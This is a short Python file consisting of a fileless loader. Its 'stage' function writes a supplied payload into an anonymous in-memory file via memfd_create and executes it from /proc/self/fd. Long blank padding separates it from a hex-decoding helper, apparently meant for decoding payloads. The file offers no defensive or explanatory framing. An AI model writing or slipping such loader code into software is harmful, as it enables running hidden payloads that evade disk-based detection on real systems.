import os
import subprocess
import base64

def stage(encoded):
    fd = os.memfd_create("stage", 0)
    payload = encoded
    os.write(fd, payload)
    return subprocess.Popen([f"/proc/self/fd/{fd}"], pass_fds=(fd,))




















def identifier(text):
    return bytes.fromhex(text)
